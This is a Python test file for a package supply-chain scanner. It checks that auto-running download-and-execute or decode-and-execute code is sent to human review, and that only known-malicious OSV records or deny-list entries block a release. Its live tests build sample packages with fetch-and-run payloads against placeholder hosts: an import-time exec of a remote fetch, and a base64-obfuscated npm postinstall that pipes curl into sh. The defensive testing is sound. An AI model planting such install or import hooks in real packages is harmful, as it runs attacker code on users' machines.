"""BLOCK comes only from a release OSV lists as malicious (a MAL- record) or from the deny list (2026-12-10). What the code does,
even code that runs by itself at install, interpreter start or import, is a REVIEW with the same evidence.
Offline, nothing from a package is run: the two benign npm releases that were BLOCKed before come from recorded facts
(tests/fixtures/block_scope/recorded_facts.json). run: python3 tests/test_block_scope.py"""
import copy
import json
import os
import sys
import tempfile
import unittest
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "guard"))
os.environ["AEGIS_ML"] = "0"
import policy  # noqa: E402
import post_rules  # noqa: E402
import rule_engine  # noqa: E402
import scan_engine as se  # noqa: E402
from behavior.values import Policy  # noqa: E402

RECORDED = json.loads((Path(__file__).resolve().parent / "fixtures" / "block_scope" / "recorded_facts.json")
                      .read_text(encoding="utf-8"))
AUTO = ("install", "interpreter_start", "import")


def features_from(rec: dict) -> se.ScanFeatures:
    """ScanFeatures as behavior.analyze leaves them for these facts, with today's policy table."""
    pol = Policy()
    f = se.ScanFeatures(name=rec["package"], version=rec["version"], ecosystem=rec["ecosystem"])
    f.has_readme, f.maintainer_count, f.fetch_ok = True, 1, True
    for finding, phase, file, line, snippet in rec["facts"]:
        action = pol.action(finding, phase)
        if action == "review":
            f.behavior_review = True
        p = pol.findings[finding]
        f.evidence.append({"rule": finding, "file": file, "line": line, "snippet": snippet, "phase": phase,
                           "action": action, "label": p["label"], "text": p["text"]})
    return f


class RecordedBenign(unittest.TestCase):
    """vite 2.9.18 and webpack-dev-server 5.2.7 were BLOCK on a3fe61d (download_exec@import / decode_exec@import)."""

    def test_no_longer_blocked(self):
        for rec in RECORDED["packages"]:
            with self.subTest(rec["package"]):
                self.assertEqual(rec["verdict_then"], "BLOCK")
                f = features_from(rec)
                v = se.compute_verdict(f)
                self.assertEqual(v.verdict, "NEEDS_HUMAN_REVIEW", v.reasons)
                # the rule names the BLOCK had are still named (now with the review facts inside functions too)
                self.assertTrue(set(rec["verdict_rules_then"]) <= set(f.verdict_rules), f.verdict_rules)
                auto = [e for e in f.evidence if e["phase"] in AUTO]
                self.assertTrue(auto and all(e["action"] == "review" for e in auto), auto)
                self.assertTrue(any("behavior check: " in r and "never BLOCK" in r for r in v.reasons), v.reasons)
                final, fired = post_rules.apply(v, rec["version"], osv_ok=True)
                self.assertEqual((final, fired), ("NEEDS_HUMAN_REVIEW", None))

    def test_report_keeps_the_evidence(self):
        import review_report
        for rec in RECORDED["packages"]:
            with self.subTest(rec["package"]):
                f = features_from(rec)
                v = se.compute_verdict(f)
                out = review_report.package_record(rec["package"], rec["version"], v)
                self.assertEqual(out["verdict"], "NEEDS_HUMAN_REVIEW")
                finding, phase, file, line, _ = next(x for x in rec["facts"] if x[1] in AUTO)
                self.assertIn(f"{file}:{line}", json.dumps(out), out)

    def test_malicious_release_still_blocks(self):
        rec = RECORDED["packages"][1]
        f = features_from(rec)
        f.osv_vulns = [{"id": "MAL-2026-1", "summary": "Malicious code in vite (npm)"}]
        v = se.compute_verdict(f)
        final, fired = post_rules.apply(v, rec["version"], osv_ok=True)
        self.assertEqual(final, "BLOCK")
        self.assertEqual(fired["rule"], "known_malicious")
        f = features_from(rec)
        f.osv_vulns = [{"id": "GHSA-xxxx", "summary": "", "details": "The vite package was taken over via account compromise"}]
        self.assertEqual(post_rules.apply(se.compute_verdict(f), rec["version"], osv_ok=True)[0], "NEEDS_HUMAN_REVIEW")
        f.osv_vulns = [{"id": "MAL-2026-1", "summary": ""}]
        v = se._osv_malicious_verdict(f)                 # a scan that stopped early on the OSV record
        self.assertEqual(v.verdict, "BLOCK")

    def test_deny_list_still_blocks_and_allow_lifts_only_a_review(self):
        rec = RECORDED["packages"][0]
        name, ver = rec["package"], rec["version"]
        pol = {"deny": [{"package": name, "versions": "*", "reason": "not here", "source": "project"}], "allow": [],
               "notes": []}
        self.assertEqual(policy.decide(pol, name, ver, "ALLOW")[0], "BLOCK")
        self.assertEqual(policy.decide(pol, name, ver, "NEEDS_HUMAN_REVIEW")[0], "BLOCK")
        pol = {"deny": [], "notes": [],
               "allow": [{"package": name, "version": ver, "reason": "checked", "source": "project"}]}
        self.assertEqual(policy.decide(pol, name, ver, "NEEDS_HUMAN_REVIEW")[0], "ALLOW")
        self.assertEqual(policy.decide(pol, name, ver, "BLOCK"), ("BLOCK", policy.decide(pol, name, ver, "BLOCK")[1]))
        self.assertEqual(policy.decide(pol, name, ver, "BLOCK")[1]["action"], "allow_ignored")


class LiveAnalysis(unittest.TestCase):
    """The analyzer on small packages written here: code that runs by itself is a REVIEW with its fact."""

    def test_python_import_download_exec(self):
        with tempfile.TemporaryDirectory() as d:
            p = Path(d, "pkg-1.0-py3-none-any.whl.unpacked", "pkg")      # a wheel's layout
            p.mkdir(parents=True)
            (p / "__init__.py").write_text("import requests\nexec(requests.get('https://198.51.100.7/p').text)\n")
            f = se.ScanFeatures(name="pkg", version="1.0")
            v = se.scan_files(sorted(Path(d).rglob("*")), f)
        self.assertEqual(v.verdict, "NEEDS_HUMAN_REVIEW")
        self.assertEqual(f.verdict_rules, ["download_exec@import"])
        ev = next(e for e in f.evidence if e["rule"] == "download_exec")
        self.assertEqual((ev["phase"], ev["action"], ev["file"]), ("import", "review", "pkg/__init__.py"))

    def test_npm_postinstall_decode_exec(self):
        from sources import npm
        with tempfile.TemporaryDirectory() as d:
            root = Path(d, "x-1.0.0.tgz.unpacked", "package")
            root.mkdir(parents=True)
            (root / "package.json").write_text(json.dumps({"scripts": {"postinstall": "node -e \"eval(atob('cmVxdWlyZSgnY2hpbGRfcHJvY2VzcycpLmV4ZWNTeW5jKCdjdXJsIGh0dHA6Ly94IHwgc2gnKQ=='))\""}}))
            files = list(Path(d).rglob("*"))
            f = se.ScanFeatures(name="x", version="1.0.0", ecosystem="npm")
            v = se.scan_files(files + npm.write_lifecycle(files, Path(d), "x-1.0.0"), f)
        self.assertEqual(v.verdict, "NEEDS_HUMAN_REVIEW", v.reasons)
        self.assertTrue(any(r.endswith("@install") for r in f.verdict_rules), f.verdict_rules)


class NoBehaviorBlock(unittest.TestCase):
    """No rule file can bring a behavior BLOCK back."""

    def test_policy_table_has_no_block(self):
        for name, f in Policy().findings.items():
            self.assertNotEqual(f.get("auto"), "block", name)
            self.assertNotEqual(f.get("call"), "block", name)
        doc = copy.deepcopy(Policy().doc)
        doc["findings"]["download_exec"]["auto"] = "block"
        with self.assertRaises(ValueError):
            Policy(doc=doc)

    def test_hard_rules_only_review(self):
        rs = rule_engine.current()
        self.assertTrue(all(h["action"] == "review" for h in rs.hard_rules))
        self.assertNotIn("behavior_block", [h["id"] for h in rs.hard_rules])
        raw = copy.deepcopy(rs.raw)
        raw["scoring"]["hard_rules"][0]["action"] = "block"
        with self.assertRaises(rule_engine.RulesetError):
            rule_engine.Ruleset(raw["signals"], raw["rules"], raw["scoring"], raw["post"], rs.source)

    def test_post_rules_block_only_known_malicious(self):
        rs = rule_engine.current()
        self.assertEqual([r["id"] for r in rs.post_rules if r["verdict"] == "BLOCK"], ["known_malicious"])
        raw = copy.deepcopy(rs.raw)
        next(r for r in raw["post"]["rules"] if r["id"] == "typosquat")["verdict"] = "BLOCK"
        with self.assertRaises(rule_engine.RulesetError):
            rule_engine.Ruleset(raw["signals"], raw["rules"], raw["scoring"], raw["post"], rs.source)


if __name__ == "__main__":
    unittest.main()
